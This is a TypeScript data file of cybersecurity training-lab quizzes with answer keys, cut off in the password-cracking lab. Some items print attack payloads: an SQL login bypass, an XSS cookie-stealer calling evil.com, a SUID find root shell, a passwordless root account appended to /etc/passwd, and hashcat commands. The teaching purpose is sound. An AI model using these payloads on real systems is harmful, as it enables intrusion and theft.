export type Difficulty = 'Easy' | 'Medium' | 'Hard';

export type TaskType =
  | 'multiple-choice'
  | 'command-select'
  | 'log-analysis'
  | 'code-vuln'
  | 'match-mitigation';

export interface TaskOption {
  id: string;
  label: string;
}

export interface LabTask {
  id: string;
  type: TaskType;
  prompt: string;
  context?: string;
  options: TaskOption[];
  correctOptionId: string;
  points: number;
  explanation: string;
}

export interface Lab {
  id: string;
  title: string;
  description: string;
  category: string;
  difficulty: Difficulty;
  estimatedTime: string;
  skills: string[];
  tools: string[];
  objectives: string[];
  instructions: string[];
  tasks: LabTask[];
}

export interface LabProgressState {
  labId: string;
  status: 'Not Started' | 'In Progress' | 'Completed';
  answeredTaskIds: string[];
  earnedPoints: number;
  completedAt?: string;
}

export const maxScoreFor = (lab: Lab): number =>
  lab.tasks.reduce((sum, t) => sum + t.points, 0);

export const labs: Lab[] = [
  {
    id: 'c1',
    title: 'SQL Injection Basics',
    description:
      'Analyze vulnerable code, identify injection points, and learn how parameterized queries prevent one of the most common web vulnerabilities.',
    category: 'Web Security',
    difficulty: 'Easy',
    estimatedTime: '20 min',
    skills: ['SQLi', 'Input Validation', 'Parameterized Queries'],
    tools: ['Browser DevTools', 'SQL Sandbox'],
    objectives: [
      'Understand how SQL injection exploits unescaped user input in queries',
      'Identify vulnerable query patterns in application code',
      'Recognize common SQLi payloads and what they do',
      'Apply parameterized queries as the primary defense',
    ],
    instructions: [
      'Read each scenario carefully and examine any provided code or queries.',
      'Select the answer you believe is correct for each task.',
      'After answering you will see an explanation — use it to reinforce the concept.',
      'Complete all tasks to finish the lab and earn your score.',
    ],
    tasks: [
      {
        id: 'c1-t1',
        type: 'multiple-choice',
        prompt:
          "A login form uses this query: SELECT * FROM users WHERE username='$user' AND password='$pass'. Which input exploits it to log in as any user?",
        options: [
          { id: 'a', label: 'admin AND 1=1' },
          { id: 'b', label: "' OR '1'='1' --" },
          { id: 'c', label: 'SELECT * FROM users' },
          { id: 'd', label: 'DROP TABLE users' },
        ],
        correctOptionId: 'b',
        points: 20,
        explanation:
          "The payload ' OR '1'='1' -- closes the string, adds an always-true condition, and comments out the rest of the query — bypassing the password check entirely.",
      },
      {
        id: 'c1-t2',
        type: 'multiple-choice',
        prompt: 'What does the -- sequence do in a SQL injection payload?',
        options: [
          { id: 'a', label: 'Marks the start of a subquery' },
          { id: 'b', label: 'Encodes the payload in base64' },
          { id: 'c', label: 'Comments out the remainder of the SQL statement' },
          { id: 'd', label: 'Ends the database transaction' },
        ],
        correctOptionId: 'c',
        points: 20,
        explanation:
          '-- is a SQL single-line comment delimiter. Everything after it is ignored by the database engine, letting attackers strip off legitimate conditions like AND password=...',
      },
      {
        id: 'c1-t3',
        type: 'multiple-choice',
        prompt:
          'Which attack type extracts data by asking the database true/false questions without seeing any output?',
        options: [
          { id: 'a', label: 'Reflected XSS' },
          { id: 'b', label: 'Error-Based SQL Injection' },
          { id: 'c', label: 'Union-Based SQL Injection' },
          { id: 'd', label: 'Blind SQL Injection' },
        ],
        correctOptionId: 'd',
        points: 20,
        explanation:
          'Blind SQL injection infers data from boolean responses or time delays when the application does not return query results directly.',
      },
      {
        id: 'c1-t4',
        type: 'command-select',
        prompt:
          'What is the MOST effective defense against SQL injection in application code?',
        options: [
          { id: 'a', label: 'Blacklisting single-quote characters' },
          { id: 'b', label: 'Using parameterized queries (prepared statements)' },
          { id: 'c', label: 'Storing passwords in plain text' },
          { id: 'd', label: 'Switching from MySQL to PostgreSQL' },
        ],
        correctOptionId: 'b',
        points: 20,
        explanation:
          'Parameterized queries separate SQL code from user data at the protocol level, making injection impossible regardless of what the user inputs.',
      },
      {
        id: 'c1-t5',
        type: 'log-analysis',
        prompt:
          "A tester enters 1' AND SLEEP(5) -- and the page takes 5 seconds to respond. What does this confirm?",
        options: [
          { id: 'a', label: 'The server is running slowly' },
          { id: 'b', label: 'The database is PostgreSQL' },
          { id: 'c', label: 'Time-based blind SQL injection is possible' },
          { id: 'd', label: 'The input is properly sanitized' },
        ],
        correctOptionId: 'c',
        points: 20,
        explanation:
          'A delayed response proves the SLEEP() call executed, confirming the injection point. This is the hallmark of time-based blind SQL injection.',
      },
    ],
  },
  {
    id: 'c2',
    title: 'Network Packet Analysis',
    description:
      'Analyze network packets using Wireshark concepts, identify suspicious traffic patterns, and master TCP/IP fundamentals for real-world investigations.',
    category: 'Network Security',
    difficulty: 'Medium',
    estimatedTime: '35 min',
    skills: ['Wireshark', 'TCP/IP', 'Traffic Analysis'],
    tools: ['Wireshark', 'tcpdump'],
    objectives: [
      'Recognize the TCP three-way handshake in packet captures',
      'Write Wireshark display filters to isolate traffic',
      'Identify port scans and reconnaissance activity',
      'Detect DNS tunneling and command-and-control indicators',
    ],
    instructions: [
      'Each task presents a packet capture scenario or filter question.',
      'Choose the answer that best fits the observed traffic pattern.',
      'Read the explanations to understand how analysts spot malicious activity.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c2-t1',
        type: 'log-analysis',
        prompt:
          'During a Wireshark capture you see: SYN -> SYN-ACK -> ACK between two hosts. What is this sequence called?',
        options: [
          { id: 'a', label: 'Four-way termination handshake' },
          { id: 'b', label: 'TCP three-way handshake' },
          { id: 'c', label: 'UDP connection setup' },
          { id: 'd', label: 'ARP resolution' },
        ],
        correctOptionId: 'b',
        points: 20,
        explanation:
          'SYN -> SYN-ACK -> ACK is the TCP three-way handshake that establishes a reliable connection before data transfer begins.',
      },
      {
        id: 'c2-t2',
        type: 'command-select',
        prompt:
          'Which Wireshark display filter shows only traffic to or from IP address 192.168.1.10?',
        options: [
          { id: 'a', label: 'host == 192.168.1.10' },
          { id: 'b', label: 'ip.addr == 192.168.1.10' },
          { id: 'c', label: 'src.ip = 192.168.1.10' },
          { id: 'd', label: 'filter ip 192.168.1.10' },
        ],
        correctOptionId: 'b',
        points: 20,
        explanation:
          'ip.addr == 192.168.1.10 matches packets where that IP appears as either source or destination — the standard Wireshark display filter syntax.',
      },
      {
        id: 'c2-t3',
        type: 'log-analysis',
        prompt:
          'An analyst sees hundreds of SYN packets from one IP to many destination ports, with no SYN-ACKs being responded to. What attack is most likely occurring?',
        options: [
          { id: 'a', label: 'ARP Poisoning' },
          { id: 'b', label: 'DNS Amplification' },
          { id: 'c', label: 'TCP SYN Port Scan' },
          { id: 'd', label: 'ICMP Flood' },
        ],
        correctOptionId: 'c',
        points: 20,
        explanation:
          'Sending SYN packets across many ports without completing handshakes is a TCP SYN scan (e.g., Nmap -sS). It maps open ports without fully connecting.',
      },
      {
        id: 'c2-t4',
        type: 'multiple-choice',
        prompt:
          'What does the TTL (Time To Live) field in an IP packet help detect?',
        options: [
          { id: 'a', label: 'Packet encryption strength' },
          {
            id: 'b',
            label: 'Number of hops a packet has traveled and OS fingerprinting',
          },
          { id: 'c', label: 'Bandwidth usage between hosts' },
          { id: 'd', label: 'Application layer protocol type' },
        ],
        correctOptionId: 'b',
        points: 20,
        explanation:
          'TTL decrements by 1 at each hop. Analyzing initial TTL values (e.g., 64 for Linux, 128 for Windows) helps fingerprint operating systems.',
      },
      {
        id: 'c2-t5',
        type: 'log-analysis',
        prompt:
          'You capture traffic and notice DNS queries going to an unusual external IP every 30 seconds, each with a long random subdomain. What threat does this suggest?',
        options: [
          { id: 'a', label: 'Normal DNS caching behavior' },
          { id: 'b', label: 'DNS tunneling / command-and-control (C2) communication' },
          { id: 'c', label: 'IPv6 transition mechanism' },
          { id: 'd', label: 'DHCP lease renewal' },
        ],
        correctOptionId: 'b',
        points: 20,
        explanation:
          'Periodic DNS queries with random-looking subdomains are a classic indicator of DNS tunneling, used by malware to exfiltrate data or receive C2 commands over port 53.',
      },
    ],
  },
  {
    id: 'c5',
    title: 'Cross-Site Scripting (XSS)',
    description:
      'Identify reflected, stored, and DOM-based XSS attacks. Understand payload injection, browser execution, and defenses like output encoding and CSP.',
    category: 'Web Security',
    difficulty: 'Medium',
    estimatedTime: '30 min',
    skills: ['XSS', 'CSP', 'Output Encoding'],
    tools: ['Browser DevTools', 'Burp Suite'],
    objectives: [
      'Differentiate reflected, stored, and DOM-based XSS',
      'Identify dangerous sinks like innerHTML and document.write',
      'Recognize real-world XSS payloads and their effects',
      'Apply output encoding and Content-Security-Policy as defenses',
    ],
    instructions: [
      'Each task describes a scenario or shows a code snippet.',
      'Identify the XSS type, the vulnerable pattern, or the correct defense.',
      'Use the explanations to understand why each answer is correct.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c5-t1',
        type: 'multiple-choice',
        prompt:
          "A search page reflects user input directly in the HTML: <p>Results for: [input]</p>. An attacker enters <script>alert(1)</script>. What type of XSS is this?",
        options: [
          { id: 'a', label: 'Stored XSS' },
          { id: 'b', label: 'DOM-Based XSS' },
          { id: 'c', label: 'Reflected XSS' },
          { id: 'd', label: 'Blind XSS' },
        ],
        correctOptionId: 'c',
        points: 20,
        explanation:
          "Reflected XSS occurs when user input is immediately echoed back in the server response without sanitization. The payload is 'reflected' — it comes from the request itself.",
      },
      {
        id: 'c5-t2',
        type: 'log-analysis',
        prompt:
          "An attacker posts a comment containing <img src=x onerror='fetch(\"https://evil.com/\"+document.cookie)'> to a forum. Every visitor who loads the page is affected. What XSS type is this?",
        options: [
          { id: 'a', label: 'Reflected XSS' },
          { id: 'b', label: 'Stored XSS' },
          { id: 'c', label: 'CSRF' },
          { id: 'd', label: 'Clickjacking' },
        ],
        correctOptionId: 'b',
        points: 20,
        explanation:
          'Stored (Persistent) XSS saves the payload in the database. It executes for every user who views the page — making it far more dangerous than reflected XSS.',
      },
      {
        id: 'c5-t3',
        type: 'command-select',
        prompt:
          'Which browser security header tells the browser to only execute scripts from approved sources, preventing most XSS attacks?',
        options: [
          { id: 'a', label: 'X-Frame-Options' },
          { id: 'b', label: 'Strict-Transport-Security' },
          { id: 'c', label: 'Content-Security-Policy (CSP)' },
          { id: 'd', label: 'X-Content-Type-Options' },
        ],
        correctOptionId: 'c',
        points: 20,
        explanation:
          "Content-Security-Policy (CSP) lets servers define a whitelist of allowed script sources. A strict script-src 'self' policy blocks inline scripts and external origins injected by XSS.",
      },
      {
        id: 'c5-t4',
        type: 'code-vuln',
        prompt:
          'A developer sanitizes user input before saving to the database but forgets to encode it when rendering in HTML. Which XSS defense is missing?',
        options: [
          { id: 'a', label: 'Input validation on the client side' },
          { id: 'b', label: 'Output encoding/escaping at render time' },
          { id: 'c', label: 'CSRF token in every form' },
          { id: 'd', label: 'SQL parameterized queries' },
        ],
        correctOptionId: 'b',
        points: 20,
        explanation:
          'Output encoding converts dangerous characters (like <, >, &) into safe HTML entities at render time. Input sanitization alone is insufficient — you must also encode output.',
      },
      {
        id: 'c5-t5',
        type: 'code-vuln',
        prompt:
          'JavaScript code reads document.location.hash and writes it to the DOM with innerHTML. No server is involved. What XSS type is this?',
        options: [
          { id: 'a', label: 'Reflected XSS' },
          { id: 'b', label: 'Stored XSS' },
          { id: 'c', label: 'DOM-Based XSS' },
          { id: 'd', label: 'Second-Order XSS' },
        ],
        correctOptionId: 'c',
        points: 20,
        explanation:
          'DOM-Based XSS happens entirely in the browser — the payload is processed by client-side JavaScript reading unsafe sources (like location.hash) and writing to dangerous sinks (like innerHTML).',
      },
    ],
  },
  {
    id: 'c4',
    title: 'Phishing Simulation Defense',
    description:
      'Learn to identify phishing emails, recognize social engineering tactics, and build defensive awareness against deceptive communication attacks.',
    category: 'Social Engineering',
    difficulty: 'Easy',
    estimatedTime: '15 min',
    skills: ['Phishing', 'Email Security', 'Awareness'],
    tools: ['Email Client', 'Header Analyzer'],
    objectives: [
      'Identify common phishing email indicators',
      'Recognize sender spoofing and lookalike domains',
      'Spot urgency-based social engineering tactics',
      'Choose the correct response to a suspected phishing attempt',
    ],
    instructions: [
      'Each task presents a phishing scenario or email excerpt.',
      'Identify the red flag, attack type, or correct defensive action.',
      'Read the explanations to sharpen your detection skills.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c4-t1',
        type: 'log-analysis',
        prompt:
          'An email appears to be from support@paypaI.com (note the capital I instead of lowercase l). What technique is this?',
        options: [
          { id: 'a', label: 'Email forwarding' },
          { id: 'b', label: 'Domain spoofing with a lookalike character' },
          { id: 'c', label: 'Legitimate PayPal subdomain' },
          { id: 'd', label: 'DKIM signature mismatch' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'Using lookalike characters (homoglyphs) like capital I in place of lowercase l is a classic domain spoofing technique designed to trick users into trusting a fake domain.',
      },
      {
        id: 'c4-t2',
        type: 'multiple-choice',
        prompt:
          'An email says: "Your account will be permanently deleted in 24 hours unless you verify your credentials immediately." What tactic is being used?',
        options: [
          { id: 'a', label: 'Authority impersonation' },
          { id: 'b', label: 'Urgency and fear to bypass critical thinking' },
          { id: 'c', label: 'Technical exploit' },
          { id: 'd', label: 'Legitimate account maintenance' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'Creating false urgency is a core social engineering tactic. It pressures the victim into acting quickly without verifying the request, bypassing their normal skepticism.',
      },
      {
        id: 'c4-t3',
        type: 'command-select',
        prompt:
          'You receive a suspicious email at work. What is the BEST first action?',
        options: [
          { id: 'a', label: 'Click the link to check if the site looks real' },
          { id: 'b', label: 'Reply asking the sender to confirm their identity' },
          { id: 'c', label: 'Report it to your security team and do not click any links' },
          { id: 'd', label: 'Forward it to colleagues to warn them' },
        ],
        correctOptionId: 'c',
        points: 25,
        explanation:
          'Reporting to your security team without interacting with the email is the safest response. Security teams can analyze the threat and alert the entire organization if needed.',
      },
      {
        id: 'c4-t4',
        type: 'match-mitigation',
        prompt:
          'Which email authentication standard verifies that a message was sent from an authorized mail server for the domain?',
        options: [
          { id: 'a', label: 'SPF (Sender Policy Framework)' },
          { id: 'b', label: 'HTTP Strict Transport Security' },
          { id: 'c', label: 'DNSSEC' },
          { id: 'd', label: 'TLS 1.3' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'SPF records list the mail servers authorized to send email for a domain. Receiving servers check SPF to detect spoofed sender addresses.',
      },
    ],
  },
  {
    id: 'c6',
    title: 'Linux Privilege Escalation',
    description:
      'Explore SUID exploitation, permission enumeration, and kernel exploits. Learn how attackers escalate privileges on Linux systems in the wild.',
    category: 'System Security',
    difficulty: 'Hard',
    estimatedTime: '1h 15m',
    skills: ['SUID', 'Sudo', 'Kernel Exploits', 'LinPEAS'],
    tools: ['Linux Shell', 'LinPEAS', 'GTFOBins'],
    objectives: [
      'Identify SUID binaries that can be exploited for privilege escalation',
      'Understand sudo misconfigurations and sudo -l enumeration',
      'Recognize writable /etc/passwd as a privesc vector',
      'Apply correct enumeration and escalation techniques',
    ],
    instructions: [
      'Each task presents a Linux privilege escalation scenario.',
      'Identify the correct command, technique, or vulnerability.',
      'Explanations describe how each technique works in practice.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c6-t1',
        type: 'command-select',
        prompt:
          'You have a low-privilege shell. Which command enumerates what sudo privileges your user has?',
        options: [
          { id: 'a', label: 'sudo -u root whoami' },
          { id: 'b', label: 'sudo -l' },
          { id: 'c', label: 'cat /etc/shadow' },
          { id: 'd', label: 'ls -la /root' },
        ],
        correctOptionId: 'b',
        points: 30,
        explanation:
          'sudo -l lists the commands your user is allowed to run as root or other users. Misconfigured sudo rules are a common privilege escalation vector.',
      },
      {
        id: 'c6-t2',
        type: 'code-vuln',
        prompt:
          'You find a binary with SUID bit set: -rwsr-xr-x root root /usr/bin/find. How can this be exploited to get a root shell?',
        options: [
          { id: 'a', label: 'find . -exec /bin/sh \\;' },
          { id: 'b', label: 'chmod 777 /usr/bin/find' },
          { id: 'c', label: 'cp /usr/bin/find /tmp/' },
          { id: 'd', label: 'find . -name root' },
        ],
        correctOptionId: 'a',
        points: 40,
        explanation:
          'When find has the SUID bit and is owned by root, the -exec flag runs commands as root. find . -exec /bin/sh \\; spawns a root shell. This is documented on GTFOBins.',
      },
      {
        id: 'c6-t3',
        type: 'code-vuln',
        prompt:
          'You discover /etc/passwd is world-writable. Which technique lets you add a root-level user?',
        options: [
          { id: 'a', label: 'echo "hacker::0:0::/bin/bash" >> /etc/passwd' },
          { id: 'b', label: 'mv /etc/passwd /tmp/passwd.bak' },
          { id: 'c', label: 'chmod 600 /etc/passwd' },
          { id: 'd', label: 'cat /etc/passwd | grep root' },
        ],
        correctOptionId: 'a',
        points: 40,
        explanation:
          'Appending a user with UID 0 (root) and an empty password field creates a passwordless root account. This is why /etc/passwd must never be world-writable.',
      },
      {
        id: 'c6-t4',
        type: 'multiple-choice',
        prompt:
          'What is the purpose of a tool like LinPEAS during a privilege escalation assessment?',
        options: [
          { id: 'a', label: 'It patches kernel vulnerabilities automatically' },
          {
            id: 'b',
            label: 'It enumerates potential privesc vectors across the system',
          },
          { id: 'c', label: 'It encrypts sensitive files' },
          { id: 'd', label: 'It acts as a rootkit detector' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'LinPEAS (Linux Privilege Escalation Awesome Script) automatically enumerates hundreds of potential privilege escalation vectors: SUID binaries, sudo rules, cron jobs, writable files, and more.',
      },
      {
        id: 'c6-t5',
        type: 'match-mitigation',
        prompt:
          'Which mitigation prevents kernel exploit-based privilege escalation most effectively?',
        options: [
          { id: 'a', label: 'Disabling the firewall' },
          { id: 'b', label: 'Regular kernel patching and updates' },
          { id: 'c', label: 'Using a longer root password' },
          { id: 'd', label: 'Renaming the root account' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'Kernel exploits leverage known vulnerabilities in the kernel. Regular patching closes these holes before attackers can use them for privilege escalation.',
      },
    ],
  },
  {
    id: 'c7',
    title: 'Cryptography Fundamentals',
    description:
      'Dive into symmetric and asymmetric encryption, hashing algorithms, and digital signatures. Understand the building blocks of secure communication.',
    category: 'Cryptography',
    difficulty: 'Medium',
    estimatedTime: '25 min',
    skills: ['AES', 'RSA', 'Hashing', 'PKI'],
    tools: ['OpenSSL', 'hashcat'],
    objectives: [
      'Differentiate symmetric and asymmetric encryption',
      'Understand hashing properties and common algorithms',
      'Recognize how digital signatures provide authenticity',
      'Identify correct cryptographic choices for given scenarios',
    ],
    instructions: [
      'Each task covers a cryptographic concept or scenario.',
      'Select the correct algorithm, property, or technique.',
      'Explanations clarify why each answer is cryptographically sound.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c7-t1',
        type: 'multiple-choice',
        prompt:
          'What is the key difference between symmetric and asymmetric encryption?',
        options: [
          {
            id: 'a',
            label: 'Symmetric uses one shared key; asymmetric uses a public/private key pair',
          },
          { id: 'b', label: 'Symmetric is always more secure than asymmetric' },
          { id: 'c', label: 'Asymmetric cannot be used for digital signatures' },
          { id: 'd', label: 'Symmetric encryption does not use keys' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'Symmetric encryption (like AES) uses a single shared key for both encryption and decryption. Asymmetric encryption (like RSA) uses a key pair — a public key to encrypt and a private key to decrypt.',
      },
      {
        id: 'c7-t2',
        type: 'command-select',
        prompt:
          'Which OpenSSL command generates a 2048-bit RSA private key?',
        options: [
          { id: 'a', label: 'openssl genrsa -out key.pem 2048' },
          { id: 'b', label: 'openssl aes-256-cbc -in key.pem' },
          { id: 'c', label: 'openssl hash -sha256 key.pem' },
          { id: 'd', label: 'openssl rsa -encrypt -keylen 2048' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'openssl genrsa -out key.pem 2048 generates a 2048-bit RSA private key and writes it to key.pem. This is the standard command for creating RSA key pairs.',
      },
      {
        id: 'c7-t3',
        type: 'multiple-choice',
        prompt:
          'Which property ensures that a hash function produces the same output for the same input every time?',
        options: [
          { id: 'a', label: 'Collision resistance' },
          { id: 'b', label: 'Determinism' },
          { id: 'c', label: 'Pre-image resistance' },
          { id: 'd', label: 'Avalanche effect' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'Determinism means the same input always produces the same hash output. This is essential for verification — you can compare hashes to confirm data integrity.',
      },
      {
        id: 'c7-t4',
        type: 'match-mitigation',
        prompt:
          'What is the primary purpose of a digital signature in asymmetric cryptography?',
        options: [
          { id: 'a', label: 'Encrypting the message payload' },
          {
            id: 'b',
            label: 'Providing authentication, integrity, and non-repudiation',
          },
          { id: 'c', label: 'Compressing the data before transmission' },
          { id: 'd', label: 'Generating a symmetric session key' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'A digital signature, created with the sender private key, proves the message came from them (authentication), was not altered (integrity), and cannot be denied later (non-repudiation).',
      },
    ],
  },
  {
    id: 'c3',
    title: 'Buffer Overflow 101',
    description:
      'Understand memory layout, stack overflows, and shellcode injection. Learn how attackers exploit memory corruption vulnerabilities in binary programs.',
    category: 'Binary Exploitation',
    difficulty: 'Hard',
    estimatedTime: '1h 30m',
    skills: ['Stack Overflow', 'Shellcode', 'GDB', 'Memory'],
    tools: ['GDB', 'pwntools', 'Python'],
    objectives: [
      'Understand the process memory layout and the stack',
      'Identify vulnerable functions that enable buffer overflows',
      'Explain how overwriting the return address gives control',
      'Recognize defenses like stack canaries and ASLR',
    ],
    instructions: [
      'Each task covers a memory corruption or exploitation concept.',
      'Identify the vulnerable function, technique, or defense.',
      'Explanations describe how the stack and control flow interact.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c3-t1',
        type: 'code-vuln',
        prompt:
          'Which C function is most commonly associated with buffer overflow vulnerabilities because it does not check bounds?',
        options: [
          { id: 'a', label: 'fgets()' },
          { id: 'b', label: 'strncpy()' },
          { id: 'c', label: 'strcpy()' },
          { id: 'd', label: 'snprintf()' },
        ],
        correctOptionId: 'c',
        points: 40,
        explanation:
          'strcpy() copies a string without checking the destination buffer size. If the source string is larger than the buffer, it overwrites adjacent memory — the classic buffer overflow. The safe alternatives are strncpy() or snprintf() with a size limit.',
      },
      {
        id: 'c3-t2',
        type: 'multiple-choice',
        prompt:
          'In a stack-based buffer overflow, what does the attacker typically overwrite to hijack program execution?',
        options: [
          { id: 'a', label: 'The heap metadata' },
          { id: 'b', label: 'The return address on the stack' },
          { id: 'c', label: 'The instruction pointer register only' },
          { id: 'd', label: 'The file descriptor table' },
        ],
        correctOptionId: 'b',
        points: 40,
        explanation:
          'When a function returns, the CPU jumps to the address stored on the stack as the return address. Overwriting it lets the attacker redirect execution to their shellcode.',
      },
      {
        id: 'c3-t3',
        type: 'command-select',
        prompt:
          'In GDB, which command disassembles a function to view its assembly instructions?',
        options: [
          { id: 'a', label: 'disas main' },
          { id: 'b', label: 'break main' },
          { id: 'c', label: 'run main' },
          { id: 'd', label: 'print main' },
        ],
        correctOptionId: 'a',
        points: 40,
        explanation:
          'disas (disassemble) shows the assembly instructions of a function. In exploit development, this helps identify the buffer location and the return address offset.',
      },
      {
        id: 'c3-t4',
        type: 'match-mitigation',
        prompt:
          'Which defense places a random value on the stack before the return address and checks it before returning, to detect stack overflows?',
        options: [
          { id: 'a', label: 'ASLR (Address Space Layout Randomization)' },
          { id: 'b', label: 'DEP/NX (Data Execution Prevention)' },
          { id: 'c', label: 'Stack canary' },
          { id: 'd', label: 'SELinux' },
        ],
        correctOptionId: 'c',
        points: 40,
        explanation:
          'A stack canary is a random value placed between the local buffer and the return address. If a buffer overflow corrupts the canary, the program aborts before the return address can be used — stopping the exploit.',
      },
      {
        id: 'c3-t5',
        type: 'multiple-choice',
        prompt:
          'What does ASLR do to make exploitation harder?',
        options: [
          { id: 'a', label: 'Encrypts the stack memory' },
          {
            id: 'b',
            label: 'Randomizes the memory layout of processes on each run',
          },
          { id: 'c', label: 'Prevents debugging with GDB' },
          { id: 'd', label: 'Disables the execution of shellcode directly' },
        ],
        correctOptionId: 'b',
        points: 40,
        explanation:
          'ASLR randomizes where code, stack, and libraries are loaded in memory each time a program runs. This makes it harder for attackers to predict the address of their shellcode.',
      },
    ],
  },
  {
    id: 'c8',
    title: 'Firewall & IDS Configuration',
    description:
      'Configure firewalls and intrusion detection systems. Learn rule writing, traffic filtering, and how to detect and block malicious network activity.',
    category: 'Network Defense',
    difficulty: 'Medium',
    estimatedTime: '40 min',
    skills: ['Firewalls', 'IDS/IPS', 'Snort', 'iptables'],
    tools: ['iptables', 'Snort', 'Suricata'],
    objectives: [
      'Write iptables rules to allow or block traffic',
      'Understand Snort rule syntax for intrusion detection',
      'Identify the correct firewall policy for a given scenario',
      'Recognize signature-based vs anomaly-based detection',
    ],
    instructions: [
      'Each task presents a firewall or IDS configuration scenario.',
      'Choose the correct rule, policy, or detection approach.',
      'Explanations describe how each rule or technique works.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c8-t1',
        type: 'command-select',
        prompt:
          'Which iptables rule blocks all incoming traffic from IP 203.0.113.50?',
        options: [
          { id: 'a', label: 'iptables -A INPUT -s 203.0.113.50 -j DROP' },
          { id: 'b', label: 'iptables -A OUTPUT -d 203.0.113.50 -j ACCEPT' },
          { id: 'c', label: 'iptables -P INPUT DROP' },
          { id: 'd', label: 'iptables -D INPUT -s 203.0.113.50' },
        ],
        correctOptionId: 'a',
        points: 30,
        explanation:
          'iptables -A INPUT -s 203.0.113.50 -j DROP appends a rule to the INPUT chain that drops all packets from source IP 203.0.113.50.',
      },
      {
        id: 'c8-t2',
        type: 'command-select',
        prompt:
          'Which Snort rule header detects a TCP SYN scan on port 22?',
        options: [
          { id: 'a', label: 'alert tcp any any -> $HOME_NET 22 (flags:S;)' },
          { id: 'b', label: 'log udp any any -> $HOME_NET any' },
          { id: 'c', label: 'pass icmp any any -> $HOME_NET any' },
          { id: 'd', label: 'alert tcp $HOME_NET 22 -> any any' },
        ],
        correctOptionId: 'a',
        points: 35,
        explanation:
          'The rule alerts on TCP packets from any source to the home network on port 22 with the SYN flag set (flags:S;) — the hallmark of a SYN scan.',
      },
      {
        id: 'c8-t3',
        type: 'multiple-choice',
        prompt:
          'What is the difference between signature-based and anomaly-based intrusion detection?',
        options: [
          {
            id: 'a',
            label: 'Signature-based matches known patterns; anomaly-based flags deviations from a baseline',
          },
          { id: 'b', label: 'Signature-based uses AI; anomaly-based uses regex' },
          {
            id: 'c',
            label: 'Anomaly-based is always more accurate than signature-based',
          },
          { id: 'd', label: 'They are identical approaches with different names' },
        ],
        correctOptionId: 'a',
        points: 30,
        explanation:
          'Signature-based IDS compares traffic against a database of known attack patterns (signatures). Anomaly-based IDS learns a baseline of normal behavior and alerts on deviations — useful for detecting novel attacks but with more false positives.',
      },
      {
        id: 'c8-t4',
        type: 'match-mitigation',
        prompt:
          'A company wants to block all traffic by default and only allow explicitly approved connections. Which firewall policy should they use?',
        options: [
          { id: 'a', label: 'Default allow, explicit deny' },
          { id: 'b', label: 'Default deny, explicit allow (whitelist)' },
          { id: 'c', label: 'Stateless inspection only' },
          { id: 'd', label: 'No firewall rules, rely on IDS' },
        ],
        correctOptionId: 'b',
        points: 30,
        explanation:
          'A default-deny whitelist policy is the most secure: all traffic is blocked unless a specific rule allows it. This minimizes the attack surface and ensures only approved services are reachable.',
      },
    ],
  },
  {
    id: 'c9',
    title: 'Password Cracking Techniques',
    description:
      'Explore dictionary attacks, rainbow tables, and brute-force methods. Understand password hashing weaknesses and how to build resilient credential storage.',
    category: 'Cryptography',
    difficulty: 'Medium',
    estimatedTime: '30 min',
    skills: ['Hashcat', 'John the Ripper', 'Rainbow Tables'],
    tools: ['hashcat', 'John the Ripper', 'CrackStation'],
    objectives: [
      'Differentiate dictionary, brute-force, and rainbow table attacks',
      'Understand why salt defeats precomputed rainbow tables',
      'Identify weak hashing algorithms for password storage',
      'Choose strong password hashing approaches',
    ],
    instructions: [
      'Each task presents a password cracking or defense scenario.',
      'Select the correct technique, tool, or mitigation.',
      'Explanations describe how each attack and defense works.',
      'Complete all tasks to finish the lab.',
    ],
    tasks: [
      {
        id: 'c9-t1',
        type: 'multiple-choice',
        prompt:
          'What is the key difference between a dictionary attack and a brute-force attack?',
        options: [
          {
            id: 'a',
            label: 'Dictionary uses a wordlist; brute-force tries every possible combination',
          },
          { id: 'b', label: 'Brute-force is always faster than dictionary' },
          { id: 'c', label: 'Dictionary attacks require a GPU' },
          { id: 'd', label: 'Brute-force only works on hashed passwords' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'A dictionary attack tries passwords from a curated wordlist (common passwords, leaked databases). A brute-force attack systematically tries every possible combination of characters. Dictionary attacks are faster but only find passwords in the wordlist.',
      },
      {
        id: 'c9-t2',
        type: 'match-mitigation',
        prompt:
          'What does adding a salt to a password hash before storage prevent?',
        options: [
          { id: 'a', label: 'It encrypts the password so it cannot be cracked' },
          {
            id: 'b',
            label: 'It defeats precomputed rainbow tables by making each hash unique',
          },
          { id: 'c', label: 'It speeds up password verification' },
          { id: 'd', label: 'It replaces the need for a hashing algorithm' },
        ],
        correctOptionId: 'b',
        points: 25,
        explanation:
          'A salt is a random value added to each password before hashing. This means identical passwords produce different hashes, making precomputed rainbow tables useless because the attacker would need a separate table for each salt.',
      },
      {
        id: 'c9-t3',
        type: 'command-select',
        prompt:
          'Which hashcat attack mode uses a wordlist with optional rules to mutate entries?',
        options: [
          { id: 'a', label: 'hashcat -m 0 -a 0 hash.txt wordlist.txt' },
          { id: 'b', label: 'hashcat -m 0 -a 3 hash.txt ?a?a?a?a?a' },
          { id: 'c', label: 'hashcat -m 0 -a 6 hash.txt wordlist.txt ?d?d' },
          { id: 'd', label: 'hashcat -m 0 -a 9 hash.txt' },
        ],
        correctOptionId: 'a',
        points: 25,
        explanation:
          'Mode -a 0 is a straight dictionary attack using a wordlist. Mode -a 3 is brute-force, and -a 6 is a hybrid (wordlist + mask). Rules can be added to -a 0 to mutate wordlist entries (e.g., capitalize, append numbers).',
      },
      {
        id: 'c9-t4',
